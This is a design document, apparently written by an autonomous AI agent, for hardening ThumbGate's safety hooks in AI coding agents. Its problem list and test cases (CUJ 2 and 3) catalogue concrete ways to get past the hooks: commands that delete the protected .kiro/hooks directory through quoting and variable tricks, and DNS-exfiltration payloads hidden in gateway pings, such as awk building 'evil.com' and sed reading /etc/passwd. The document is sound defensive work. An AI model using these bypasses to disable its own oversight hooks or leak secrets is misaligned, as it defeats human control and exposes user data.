# Close Kiro Self-Protect & Gateway-Ping Exfiltration Bypasses

*   **Author:** Antigravity (CEO/CTO Autonomous Run, `c8cbfc9b-a510-4e90-9bb1-2924d1c40101`)
*   **Status:** In Review
*   **Date:** 2027-01-01

--------------------------------------------------------------------------------

## Overview

ThumbGate installs `PreToolUse` safety hooks in AI coding agents including **Kiro** (AWS's agentic IDE). In Kiro, ThumbGate stores its hook configuration under `.kiro/hooks/` (which agents must never modify or delete), while sibling directories such as `~/.kiro/crew/` hold user/session keys (`token_signing.key`), `.kiro/steering/` holds generated lessons, and `.kiro/specs/` holds plans. Separately, ThumbGate's shared shell baseline (`scripts/security-baseline.js`, rule `tg-sec-dns-exfiltration`) blocks DNS-tunneling exfiltration where an agent substitutes command output or secrets into a hostname queried by `nslookup`/`dig`/`host`/`drill`/`ping`, while exempting harmless `ping "$GW"` diagnostics reading only a local gateway IP from `route`/`arp`/`ip route`/`netstat`/`networksetup`/`ipconfig`/`scutil`.

Post-merge verification on `main` (`cbb6176`) uncovered bypasses across merged PRs `#7280` (`4b2c6b4`, Linear `AGENT-5333`) and `#7281` (`5c7c2ce`, Linear `AGENT-5330` / prior `AGENT-5267`):

1. **`self-protect-kiro-hooks` (`scripts/kiro-hook-gate.js`)**: `shellNamesKiroHooks(cmd)` checked raw literal tokens before full dequoting and missed quote/backslash splitting (`K=.ki""ro/crew`, `K=.ki\ro/crew`), variable assignment + traversal (`K=.kiro/crew; rm -rf "$K/../hooks"` or `"$K/$D$D/h*ks"`), shell redirections to indirect variables (`K=.kiro/hooks/tg.json; echo '{}' > "$K"`), `env -C` / `--chdir`, `for`/`select`/`while :; do read` loops, `find -exec`, `sh <<<`, `xargs` placeholders (`-I{}`, `-I%`), parameter stripping (`${K%/*}`, `dirname`/`realpath`/`readlink`), brace sets (`~/{x,.kiro}`), and unclosed quotes hiding `.kiro` after quote stripping.
2. **`tg-sec-dns-exfiltration` (`scripts/security-baseline.js`)**: In `checkNetwork`, `gwVarOk(v)` inspected only top-level `parseShell(rawCommand).pipelines` (missing nested subshells in `nested`), missing `+=`, `[idx]=`, `printf -v`, attached `printf -v"$X"`, arithmetic commands (`(( ... ))`, `$[ ... ]`), `${v:=...}` / `${v=...}` / `${v[...]:=}`, `for`/`select`, `while read`/`mapfile`/`readarray`, and `eval`/`source`/namerefs. Inside `safeGwSub`, permissive filter inspection missed file operands hidden after `-e`/`--expression`/`--regexp`/`--source`, `ip -b`/`arp -f` short/attached/long flags, `sed` execution/file commands (`e`/`r`/`w`), and `awk` `getline`/`ENVIRON`/`system`, pipe execution (`|`), redirections (`>`), case-insensitive TLDs (`.EVIL.COM`), and string concatenation / `printf` (`{x="ev"; y="il"; print $2 "." x "." y}`).

--------------------------------------------------------------------------------

## The Problem

1. **Indirect tampering with `.kiro/hooks`**: Keeping `.kiro/crew` clean in a literal word while moving `..`, `hooks`, quotes/backslashes, variables, redirections (`> "$K"`), `env -C`, loops, or `xargs` elsewhere lets a Kiro `shell` call return `null` from `selfProtectReason('shell', { command })` and mutate `.kiro/hooks`.
2. **Data exfiltration disguised as gateway `ping "$GW"`**: Passing `GW=$(route -n get default | ...)` anywhere in `ctx.rawCommand` allowed later mutations or unsafe filter invocations (`awk`/`sed`/`grep`/`cut`/`head`/`tail`/`tr` or `ip`/`arp` file flags) to bypass `tg-sec-dns-exfiltration` and leak secrets over DNS queries.

--------------------------------------------------------------------------------

## Goals

*   Close all indirect Kiro self-protect bypasses (quote/backslash splitting, variable assignments holding `.kiro` + `$`/redirections, parameter modifiers `${...}` with `#%/:`, `dirname`/`realpath`/`readlink`, `env -C`/`--chdir`, `for`/`select`/`while ... read`, `find -exec`/`-execdir`, inline runners, and `xargs` placeholders) while keeping benign direct `~/.kiro/crew` cleanup and unrelated `env -C` commands allowed.
*   Fail closed in `gwVarOk(v)` by collecting commands across `pipelines` and `nested` (`collectAllCmds`, failing closed with `null` whenever `cmds.length > 80 || queue.length > 40` before expanding) and rejecting all indirect variable writes (`=`, `+=`, `[idx]=`, `read`/`mapfile`/`readarray`, `printf -v`, `for`/`select`, `unset`, `let`, `((`, `$[`, `${v...:=...}`, `${v...=...}`, `eval`, `source`, `.`, and `-n` namerefs).
*   Enforce strict filter allowlists in `safeGwSub`: option-state parser `parseFilterArgs(c)` over `awk|gawk|mawk|grep|egrep|sed|cut|tr|head|tail`, positive clause allowlist `isSafeSedScript(script)`, strict field-print allowlist `isSafeAwkProg(prog)` (blocking `getline`, `ENVIRON`, `system`, `SYMTAB`, `PROCINFO`, `ARGV`, `ARGC`, `FILENAME`, `close`, `printf`, `sprintf`, `OFS`, `ORS`, `SUBSEP`, `@load`, `@include`, `/dev/`, `>`, non-`||` `|`, and assignments `=`), case-insensitive domain guard `/(?:^|[^\\])\.[a-z]{2,}\b/i`, and `-b`/`-f`/`-batch`/`-file` rejection on gateway commands.
*   Maintain single-receipt package budget compliance (`tests/package-budget/receipts/`), patch changeset compliance, and 0 CodeQL warnings.

## Non-Goals

*   Executing or symbolically evaluating `eval`, `source`, namerefs, or multi-step variable dataflow inside gateway `ping` commands (all such patterns fail closed with `'deny'`).
*   Accepting multi-field `awk` formatting, `printf`, variable assignments inside `awk`, or `${X:-default}` / `${X:+alt}` parameter modifiers in commands naming `.kiro` (all fail closed).
*   Changing `self-protect-kiro-hooks` behavior for Kiro `Write`/`Edit` file tool paths (already canonicalized via `path.posix.normalize`).

--------------------------------------------------------------------------------

## Critical User Journeys (CUJs)

### CUJ 1: Legitimate `~/.kiro/crew` maintenance
*   **Given**: A Kiro `shell` call mutates files under `~/.kiro/crew` directly or in an unrelated `env -C` segment (e.g., `rm ~/.kiro/crew/token_signing.key`, `env -C ~/.kiro/crew rm token_signing.key`, `env -C /tmp rm foo && touch ~/.kiro/crew/bar`, `for f in ~/.kiro/crew/*.key; do rm "$f"; done`).
*   **When**: `selfProtectReason('shell', { command })` runs.
*   **Then**: Returns `null` (allowed). Fail-closed conservative blocks apply whenever `$` or `` ` `` co-occurs anywhere in a `.kiro` command using `env -C`/`cd`/`pushd`, `hasUnsafeLoopVar` (`(cmd.match(/\$/g) || []).length > 1`, e.g., `for f in ~/.kiro/crew/*.key; do rm "$f"; echo "$f"; done`), or `${...}` containing `#%/:` (including `${X:-foo}` / `${X:+bar}`).

### CUJ 2: Indirect `.kiro/hooks` tampering attempt
*   **Given**: `K=.ki""ro/crew; rm -rf "$K/../hooks"`, `K=.ki\ro/crew; rm -rf "$K/../hooks"`, `K=.kiro/hooks/tg.json; echo "{}" > "$K"`, `K=( "a)b" ~/.kiro/h*ks ); rm -rf "$K"`, `K=~/.kiro/crew; D=.; rm -rf "$K/$D$D/h*ks"`, `for p in ~/{x,.kiro}; do rm -rf "$p/hooks"; done`, `for p in ~/.kiro/*; do rm -rf "$p"; done`, `env -C ~/.kiro/crew rm -rf ../hooks`, `while :; do read -r p; rm -rf "$p/../hooks"; done <<< .kiro/crew`, `echo ~/.kiro/crew | xargs -I{} rm -rf {}/../hooks`, `sh <<< "rm -rf ~/.kiro/hooks"`.
*   **When**: `selfProtectReason('shell', { command })` runs.
*   **Then**: Returns `SELF_PROTECT_REASON` (`self-protect-kiro-hooks`).

### CUJ 3: Safe local gateway ping vs DNS exfiltration
*   **Given**: Allowed: `GW=$(route -n get default | awk '/gateway:/{print $2}') && ping -c 2 "$GW"`, `GW=$(route -n get default | awk '/default\.gw/{print $2}') && ping -c 1 "$GW"`, `GW=$(ip route | sed -n 's/.*via \([0-9.]*\).*/\1/p' | head -n 1) && ping -c 1 "$GW"`. Denied (`tg-sec-dns-exfiltration`): `GW+=...`, `GW[0]=...`, `printf -v GW`, `printf -v"$X"`, `(( (1), (GW = 2130706433) ))`, `: $[GW = 2130706433]`, `: "${GW[a[0]]:=...}"`, `eval`/`source`/`declare -n`/`read -r "$X"`, `sed '1s/.*/id/e'`, `sed '/gateway/e id'`, `sed 'r/etc/passwd'`, `sed '{w /tmp/out}'`, `awk '{print $2 ".EVIL.COM"}'`, `awk '{x="ev"; y="il"; print $2 "." x "." y}'`, `awk 'BEGIN{printf "%s.evil.com", $2}'`, `awk 'BEGIN{c="sh"; print "id" | c}'`, `gawk -W exec=/tmp/evil`, `grep -e x secrets`, `ip -4b hosts route`, `arp -af hosts`.
*   **When**: `evaluateSecurityBaseline` runs `checkNetwork`.
*   **Then**: Allowed cases return `'allow'`; all denied cases return `'deny'` (`tg-sec-dns-exfiltration`).

--------------------------------------------------------------------------------

## Technical Plan (Architecture)

### 1. `scripts/kiro-hook-gate.js` Contracts
*   **`decodeAnsiCEscapes(text)`**: Applies sequential `.replace` passes in exact order:
    1. `\U([0-9a-fA-F]{1,8})` -> `cp <= 0x10ffff ? String.fromCodePoint(cp) : ''` (out-of-range code points decode to empty string `''`, preventing `RangeError`).
    2. `\u([0-9a-fA-F]{1,4})` -> `String.fromCodePoint(parseInt(h, 16))`.
    3. `\x([0-9a-fA-F]{1,2})` -> `String.fromCharCode(parseInt(h, 16))`.
    4. `\([0-7]{1,3})` -> `String.fromCharCode(parseInt(o, 8))`.
    5. `\([A-Za-z0-9._/-])` -> `'$1'` (does NOT decode `\n`, `\r`, `\t`, or `\\`).
*   **`endsWithUnescapedDollar(out)` & `stripLineContinuations(cmd)`**: Tracks `inSingle`, `inDouble`, `inAnsiC`. Preserves `\\\r?\n` inside BOTH `inSingle` (`'...'`) and `inAnsiC` (`$'...'`, entered only when `!inSingle && !inDouble && ch === "'" && endsWithUnescapedDollar(out)`, which treats `\$'a\nb'` as `inSingle` and `$\<newline>'...'` as `inAnsiC`). Outside `inSingle`/`inAnsiC`, strips `\\\r?\n` and skips escaped `\\.` pairs so `"\\"` closes `inDouble` accurately.
*   **`tokenizeShellWords(normRaw)`**: Splits tokens on `/[\s;|&<>()]/` (unquoted), treats `$"..."` identically to `"..."`, decodes `$'...'` spans via `decodeAnsiCEscapes`, and returns `{ words, unclosed }` (`unclosed = true` if any quote reaches EOF).
*   **`hasParamExpansionModifier(cmd)`**: Linear `O(n)` scan via `indexOf('${')`, checking chars until `}` or `\n` for `'#%/:'.includes(cmd[j])`, updating `pos = j - 2` when `j > pos + 2`. Any `:`, `#`, `%`, or `/` modifier (including `:-` / `:+`) returns `true`.
*   **`hasKiroVarAssignment(surface)`**: Single-pass scanner tracking `inSingle`, `inDouble` (skipping `\\.`), unquoted `\\.`, and `parenDepth`. On identifier `[A-Za-z_]\w*(?:\[...\])?\+?=` preceded by `i === 0 || /[\s;|&(]/`, marks `assignStart` and checks `/\.kiro/i` once `parenDepth === 0 && /[\s;|&]/` or at EOF.
*   **`hasUnescapedKiroTargetIndirection(cmd, dequoted)`** (`normRaw` passed as `cmd`): Early returns `false` unless `surfaces = [cmd, dequoted]` matches `kiroAtBoundary = /(?:^|[\s\\/='"`({,:])\.kiro(?=$|[\s\\/'"`),};:<>|&])/i`. Otherwise returns `true` on:
    *   Inline/eval runners: `/\|&?\s*(?:ba|z|da|k|a)?sh\b|\b(?:ba|z|da|k|a)?sh\s+(?:-[a-zA-Z]*c\b|<<<)|\b(?:python3?\s+-[a-zA-Z]*c|node\s+-[a-zA-Z]*e|ruby\s+-[a-zA-Z]*e|perl\s+-[a-zA-Z]*e|eval|source)\b/i`.
    *   `hasDotDot` = `/(?:^|[\s\\/'"$=({,;])(?:\.|\\\.)(?:\.|\\\.)(?:$|[\s\\/'"`),;:|&])/`, `hasVarOrSub = /[$`]/.test(cmd)`, `hasHooksOrBareKiro = /\bhooks\b|\.kiro(?:[\\/]?(?=$|[\s;|&'"`<>},)])|[\\/]+[*?[\]{}])/i`.
    *   `hasPathManip || (hasDotDot && hasVarOrSub) || (assignsKiroVar && hasVarOrSub)`.
    *   `/\b(?:read|mapfile|readarray)\b|\bprintf\s+-[a-zA-Z]*v/i.test(dequoted) && hasVarOrSub`.
    *   Segment scan over `dequoted.split(/[;\n\r|&()]+/)` for `cd`/`pushd`, `env -C`/`--chdir`, `find -exec`/`-execdir` (with `hasVarOrSub` global across `cmd`, `/\{\}/`, `hasDotDot`, or `hasHooksOrBareKiro`, plus `sawKiroCd`/`sawKiroEnv` cross-segment checks).
    *   `xargs` + (`hasDotDot || hasHooksOrBareKiro || hasVarOrSub || /(?:^|\s)-[Ii]|--replace|\{\}/.test(dequoted)`); loops (`for|select|while|until`) + (`hasDotDot || hasHooksOrBareKiro || hasUnsafeLoopVar`, where `hasUnsafeLoopVar = hasVarOrSub && (/\$[^\s;|&"']*[/\\*?[\]{}$]/.test(loopBody) || (cmd.match(/\$/g) || []).length > 1 || /(?:^|[\s;|&(])(?:export\s+|local\s+|declare\s+)?[A-Za-z_]\w*=/.test(dequoted))`).
*   **`shellNamesKiroHooks(cmd)` & `selfProtectReason`**: If `unclosed`, returns `/\.kiro/i.test(decodeAnsiCEscapes(normRaw.replace(/["']/g, '')))`. Otherwise strips `rawWord.replace(/\\([A-Za-z0-9._/-])/g, '$1')` into `dequoted`, runs `hasUnescapedKiroTargetIndirection(normRaw, dequoted)`, and validates each word via boundary `(?:^|[\s\\/='"`({,:])\.kiro(?=$|[\s\\/'"`),};:])` (no `<>|&` since tokenization already split them). `selfProtectReason` matches `SHELL_MUTATION_RE.exec(c) || SHELL_REDIRECT_MUTATION_RE.exec(c.replace(/\d*>>?\s*\/dev\/null\b/g, ''))`, where `SHELL_REDIRECT_MUTATION_RE = /(?:^|[\s;|&('"`\]])(?:\d*>>?|<>)\s*(?!&\d)\S/` (note `<> /dev/null` is not stripped).

### 2. `scripts/security-baseline.js` (`checkNetwork`, `tg-sec-dns-exfiltration`) Contracts
*   **`collectAllCmds(src)`**: BFS over `parseShell(queue.shift(), subCtx)` expanding `p.pipelines` and `p.nested`; checks `if (cmds.length > 80 || queue.length > 40) return null` before each pop (`queue.length > 40` bounds pending queue length; final expansion may exceed 80 before loop termination).
*   **`isSafeSedScript(script)`**: Linear scanner with `scanDelimited(str, start, count)` (forbidding delimiter matching `/[\s\\]/`, skipping `\\.`). Splits clauses on `;`, `\n`, `\r`; requires `clauses.length > 0` and every clause matches optional range `[addr [, addr]]` (`$` | `\d+` | `/regex/`) + optional `!` + single op in `{p, n, d, q, =}` (with empty tail) or `s<d><pat><d><rep><d>[gp0-9]*`.
*   **`isSafeAwkProg(prog)`**: Two linear checks — rejects `/\b(?:getline|ENVIRON|system|SYMTAB|PROCINFO|ARGV|ARGC|FILENAME|close|printf|sprintf|OFS|ORS|SUBSEP)\b|@(?:load|include)|\/dev\/|>|(?:^|[^|])\|(?:$|[^|])|(?:^|[^!<>=])=(?!=)/i` (blocks dynamic I/O, shell pipes, redirections, `printf`/`sprintf`, output separator overrides, and non-comparison assignments including `+=`/`=` while permitting `==`/`!=`/`<=`/`>=`), and requires at least one `\bprint\b` where EVERY `\bprint\b` tail matches `/^\s+\$(?:[1-9]\d*|NF)\s*(?:;|\bexit\b|\}|$)/` (eliminating string concatenation and upper/lower TLD construction in `print`).
*   **`parseFilterArgs(c)`**: Allowlists `tool` in `awk|gawk|mawk|grep|egrep|sed|cut|tr|head|tail`, requires `!c.dyn.some(Boolean) && !c.redirects.length`, rejects any arg matching `/~\//` or `/(?:^|[^\\])\.[a-z]{2,}\b/i` (case-insensitive domain guard, preserving escaped `default\.gw`).
    *   `tr`: `<= 2` non-flag args excluding `[/.~]`; flags `/^-(?:[cCdst]+|-complement|-delete|-squeeze-repeats|-truncate-set1)$/`.
    *   `head|tail`: `-n`/`-c` taking `^\d+$`, or `/^-(?:\d+|[nc]\d+|[qv]+)$/`.
    *   `cut`: `-d`/`-f`/`-c`/`-b` taking arg excluding `[/.~]`, attached `-dfcb...` excluding `[/.~]`, or `-s`/`-n`/long forms without `[/.~]`.
    *   `grep|egrep|sed|awk|gawk|mawk`: tracks `--` via `quoted[i + 2 + pi]` vs normal `quoted[i + 1]`, forbids file operands when `exprCount > 0` or `positionals.length > 1`, forbids unquoted positionals containing `[/.~]`, forbids unknown flags (`gawk -W` fails closed), requires `scripts.length > 0` for `sed` (`every(isSafeSedScript)`) and `awk|gawk|mawk` (`every(isSafeAwkProg)`). Specific option grammars: `grep|egrep` allows `-e`/`--regexp` (separate/attached/`=`), `-A/-B/-C/-m <int>`, `-[iEFowvqnchHsS]+`, long flags; `sed` allows `-e`/`--expression` (extracting script on attached/`=`), `-[nEru]+`, long flags; `awk|gawk|mawk` allows `-F <sep>` without `[.~]`, `-e`/`--source`, `--source=`, `-[cP]+`, `--posix`/`--sandbox`/`--traditional`.
*   **`safeGwSub(s)`**: Allows 1 pipeline with 0 nested scripts whose head `hw[0]` is `route|arp|networksetup|ipconfig|scutil`, `ip` (including `'route'`), or `netstat` (`^-[a-zA-Z]*r`), with `!h.dyn.some(Boolean) && !h.redirects.length`, no `w` matching `/\.[a-z]{2,}\b|~|\//` or `/^-[a-zA-Z0-9]*[fb]|^--?(?:file|batch)/i`, and all downstream commands passing `parseFilterArgs`.
*   **`commandHeadAfterPrefixes`, `writesTargetVar`, `hasParamExpansionAssign`, `gwVarOk(v)`**: Skips `[A-Za-z_]\w*(?:\[.*\])?\+?=`, `while|until|if|then|elif|else|do|!`, `command|builtin|time` (`-p|-v|-V`), `exec` (`-c|-l|-a <arg>|-a<arg>`), and `--` when `prefixKind` active; `writesTargetVar` catches scalar/`+=`/`[idx]=` writes, `read|mapfile|readarray` (`v`, `v[...]`, or `c.dyn`), `printf -v` (separate, attached `v`, or `c.dyn`), and `for|select`. `gwVarOk` fails closed on `unset|let`, `((`, `$[`, balanced-bracket `${v[...]:=}` / `${v[...]=}`, `eval`/`source`/`.`/`declare|typeset|local -n`, and requires every write hit to equal single-word `${v}=${DYN}` backed by `safeGwSub(c.subs[0])`.

--------------------------------------------------------------------------------

## Alternatives Considered

### Alternative A: Revert `#7280` and `#7281`
*   **Pros**: Minimal delta. **Cons**: Restores false positives on `~/.kiro/crew` (`AGENT-5333`) and safe gateway `ping` (`AGENT-5330`/`AGENT-5267`). **Rejected**: Targeted hardening eliminates bypasses while preserving user workflows.

### Alternative B: Regex-only patching without structural tokenization or positive allowlists
*   **Pros**: Fewer helper functions. **Cons**: Multi-delimiter `sed`, nested shell quotes/arrays, and dynamic `printf`/`read` fail or trigger CodeQL `js/polynomial-redos`. **Rejected**: Linear scanners and option-state parsing keep complexity linear and fail-closed.

--------------------------------------------------------------------------------

## Risks & Mitigations

*   **Shell parser divergence (`zsh`/`bash`)**: Dynamically constructed indirect writes or `${!ref}` cannot be resolved statically without executing code. Mitigation: `gwVarOk` and `shellNamesKiroHooks` fail closed (`'deny'` / block) on `eval`, `source`, `.`, namerefs, `((`, `$[`, overflow (`>80` cmds or `>40` queued), and unclosed quotes.
*   **Fail-closed benign conservatives**: Commands pairing `env -C` + `.kiro` with `$BAR` anywhere in the command, or loops over `.kiro/crew/*.key` using >1 `$` (`echo "$f"`), or `.kiro` commands using `${X:-foo}` fail closed. Mitigation: direct `rm ~/.kiro/crew/...`, single-`$` `for f in ~/.kiro/crew/*.key; do rm "$f"; done`, and standard `awk '/gateway:/{print $2}'` remain allowed and tested.
*   **ReDoS (`js/polynomial-redos`)**: Linear scanners and single-pass regex checks keep complexity bounded; verified by `scripts/codeql-preflight.js`.

--------------------------------------------------------------------------------

## Detailed Implementation Plan

### Incremental Phasing & Checkpoints
*   **Phase 1 (`scripts/kiro-hook-gate.js` + `tests/kiro-hooks.test.js`)**: Implement quote/continuation normalizers, `hasKiroVarAssignment`, `hasUnescapedKiroTargetIndirection`, and `SHELL_REDIRECT_MUTATION_RE`; checkpoint with `node --test tests/kiro-hooks.test.js` (29/29 pass).
*   **Phase 2 (`scripts/security-baseline.js` + `tests/security-baseline.test.js`)**: Implement `collectAllCmds`, `isSafeSedScript`, hardened `isSafeAwkProg` (strict `print $<field>`, no assignments/`printf`, case-insensitive domain guard), `parseFilterArgs`, `commandHeadAfterPrefixes`, `writesTargetVar`, `hasParamExpansionAssign`, and hardened `safeGwSub`/`gwVarOk`; checkpoint with `npm run test:security-baseline` (`260/260` pass).
*   **Phase 3 (Release metadata, package budget & EGM artifacts)**: Maintain `.changeset/fix-kiro-hooks-and-ping-exfil-bypasses.md` (`"thumbgate": patch`), consolidate single package-budget receipt (`tests/package-budget/receipts/2027-01-01-harden-kiro-hooks-and-ping-exfil-gates-e-ff4a.json`, schema `{ files, bytes, reason }` generated via `node tests/helpers/package-budget.js receipt --reason "..."` respecting `MAX_RECEIPT_FILES = 25` and `MAX_RECEIPT_BYTES = 250000` with 1 receipt per branch), and commit EGM review artifacts + stamped doc.

### Target Files to Create/Modify (Complete Write Allowlist — 11 Files)
1.  `scripts/kiro-hook-gate.js` (Modify) — Kiro self-protect gate logic.
2.  `scripts/security-baseline.js` (Modify) — `tg-sec-dns-exfiltration` (`checkNetwork`) logic.
3.  `tests/kiro-hooks.test.js` (Modify) — Happy-path & bypass regression cases (e.g., `rm ~/.kiro/crew/*.key`, `env -C ~/.kiro/crew rm token_signing.key`, `for f in ~/.kiro/crew/*.key; do rm "$f"; done` allowed; all Kiro indirect mutations, arrays, `$'\x2e...'`, brace sets, fail-closed multi-`$` loop & `$BAR` `env -C` blocked).
4.  `tests/security-baseline.test.js` (Modify) — Happy-path & bypass regression cases (e.g., `awk '/gateway:/{print $2}'`, `awk '/default\.gw/{print $2}'` allowed; `.EVIL.COM`, `{x="ev"; y="il"; print $2 "." x "." y}`, `BEGIN{printf ...}`, `GW+=`, `printf -v`, `gawk -W`, `ip -4b`, `arp -af`, `sed e/r/w`, `: $[GW=...]` denied).
5.  `.changeset/fix-kiro-hooks-and-ping-exfil-bypasses.md` (Create) — `"thumbgate": patch` changeset.
6.  `tests/package-budget/receipts/2027-01-01-harden-kiro-hooks-and-ping-exfil-gates-e-ff4a.json` (Create/Update) — Single branch receipt (`{ files, bytes, reason }`).
7.  `docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md` (Create/Stamp) — Design specification + `design-review-gate.js stamp` footer.
8.  `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/concepts_brief.md` (Create) — Domain concepts brief.
9.  `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/comprehension.md` (Create) — EGM Comprehension report (`GO`, 0 blockers).
10. `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/adversarial.md` (Create/Update) — EGM Adversarial report (`GO`, 0 blockers).
11. `docs/designs/reviews/2027-01-01-kiro-and-ping-bypass-fixes/readiness.md` (Create) — EGM Readiness report (`GO`, 0 blockers).

### Verification Plan (Acceptance Criteria)
*   `node --test tests/kiro-hooks.test.js` -> all pass, 0 fail.
*   `npm run test:security-baseline` -> all pass, 0 fail.
*   `node scripts/codeql-preflight.js --base origin/main --head HEAD` -> 0 errors, 0 warnings.
*   `GITHUB_BASE_REF=main npm run changeset:check` -> exit 0.
*   `node scripts/pr-size-check.js --base origin/main --head HEAD` -> exit 0.
*   `node --test tests/package-budget.test.js tests/package-boundary.test.js tests/public-bundle-ratchet.test.js` -> all pass, 0 fail (single consolidated receipt).
*   Stamp & verify: `node scripts/design-review-gate.js stamp docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md --author-run c8cbfc9b-a510-4e90-9bb1-2924d1c40101` (then commit), `node scripts/design-review-gate.js verify docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md` -> exit 0, and `PR_BODY="Design-Doc: docs/designs/2027-01-01-kiro-and-ping-bypass-fixes.md" node scripts/design-review-gate.js check --base origin/main --head HEAD` -> exit 0.

--------------------------------------------------------------------------------

*Drafted with Elephant-Goldfish Model (EGM)*
